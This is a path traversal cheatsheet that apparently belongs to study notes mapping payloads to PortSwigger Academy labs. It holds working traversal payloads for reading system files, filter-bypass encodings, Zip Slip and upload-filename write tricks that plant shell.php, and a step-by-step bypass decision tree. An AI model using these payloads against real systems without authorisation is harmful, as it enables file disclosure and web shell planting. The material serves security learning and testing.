# Path Traversal — Cheatsheet and PortSwigger Lab Mapping

## 1. Payload Cheatsheet

### Academy-covered variants (file 02)

| Technique | Example | Notes file |
|---|---|---|
| Simple traversal, no filtering | `../../../etc/passwd` | 02 |
| Absolute path bypass | `/etc/passwd` | 02 |
| Non-recursive strip bypass | `....//....//....//etc/passwd` | 02 |
| Double URL-encode bypass | `..%252f..%252f..%252fetc/passwd` | 02 |
| Start-of-path validation bypass | `/var/www/images/../../../etc/passwd` | 02 |
| Null byte extension bypass | `../../../etc/passwd%00.png` | 02 |

### Beyond-lab encoding and platform variants (file 03)

| Technique | Example | Notes file |
|---|---|---|
| Overlong UTF-8 encoding | `..%c0%ae%c0%ae/etc/passwd` | 03 |
| Backslash separator (Windows) | `..\..\..\windows\win.ini` | 03 |
| Mixed separator | `..\/..\/..\/etc/passwd` | 03 |
| Tomcat path-parameter trick | `/admin/..;/images/../../../etc/passwd` | 03 |
| Case-based bypass (case-insensitive FS) | `../../../ETC/PASSWD` | 03 |

### Impact-escalation patterns (file 04)

| Technique | Example | Notes file |
|---|---|---|
| Zip Slip (archive extraction) | ZIP entry named `../../../../var/www/html/shell.php` | 04 |
| Upload-filename traversal | `Content-Disposition: filename="../../../../var/www/html/shell.php"` | 04 |
| Nginx `alias` misconfiguration | `GET /static../etc/passwd` against a misconfigured `alias` block | 04 |

## 2. Filter-Bypass Decision Tree

A practical order to try things in, once a candidate parameter is identified:

1. **Raw traversal:** `../../../etc/passwd`. If it works, stop — no further bypass needed.
2. **Blocked with a generic 403, no app-level error page?** Likely an edge/WAF rule. Try encoding variants first (double URL-encode, overlong UTF-8) before assuming the application itself is unreachable this way.
3. **Blocked with an app-level error distinguishing "bad input" from "not found"?** Likely the application's own filter. Determine what kind of check it's doing:
   - Rejects any `../`? → try absolute path (`/etc/passwd`) and non-recursive-strip doubling (`....//`).
   - Accepts absolute path but requires a known prefix? → try prefix-plus-traversal (`/var/www/images/../../../etc/passwd`).
   - Requires a specific extension at the end? → try null byte truncation (legacy stacks only) or look for a second parameter/header that sets content-type independently of the filename.
4. **Suspected Windows back end?** Add backslash and mixed-separator variants.
5. **Suspected Java/Tomcat back end?** Add the `..;/` path-parameter trick.
6. **All of the above blocked?** Check for blind detection signals (file 05, section 5) before concluding the parameter isn't exploitable — a filter can be airtight for *visible* output while still being exploitable blindly.

## 3. PortSwigger Web Security Academy — Path Traversal Labs (Verified Correct Order)

All six labs in this topic are rated **APPRENTICE**.

| # | Difficulty | Lab Name | Bypass Technique | Notes File |
|---|---|---|---|---|
| 1 | APPRENTICE | File path traversal, simple case | Raw `../` sequences, no filtering at all | 02 |
| 2 | APPRENTICE | File path traversal, traversal sequences blocked with absolute path bypass | Supplying an absolute path (`/etc/passwd`) instead of a relative traversal | 02 |
| 3 | APPRENTICE | File path traversal, traversal sequences stripped non-recursively | Doubled sequences (`....//`) that reconstruct `../` after a single-pass strip | 02 |
| 4 | APPRENTICE | File path traversal, traversal sequences stripped with superfluous URL-decode | Double URL-encoding (`%252f`) so the sequence reassembles after the filter runs | 02 |
| 5 | APPRENTICE | File path traversal, validation of start of path | Prefixing the required base directory before the traversal sequence | 02 |
| 6 | APPRENTICE | File path traversal, validation of file extension with null byte bypass | `%00` null byte truncation before a required `.png`/`.jpg` suffix | 02 |

## 4. Testing Checklist

- [ ] Identify candidate parameters by name and feature context (file 05, section 1).
- [ ] Baseline a normal request, then sweep all six Academy variants in order (file 02).
- [ ] If blocked, sweep the beyond-lab encoding/separator variants, informed by any inferred back-end platform (file 03).
- [ ] Load a traversal wordlist into Intruder/ffuf with a `root:` (or OS-appropriate) grep match for fast triage across many payloads at once (file 05, section 3–4).
- [ ] Check for blind detection signals (error/timing/out-of-band) before concluding a parameter is not exploitable (file 05, section 5).
- [ ] On confirmed read access, pivot immediately to high-value targets — application config, source code — rather than stopping at the PoC file (file 04, section 5).
- [ ] For any file-upload or archive-extraction feature, specifically test write-traversal via the filename/entry-name field, not just read parameters (file 04, section 4).
- [ ] State read vs. write, and web-servable vs. not, explicitly in any report (file 05, section 6).
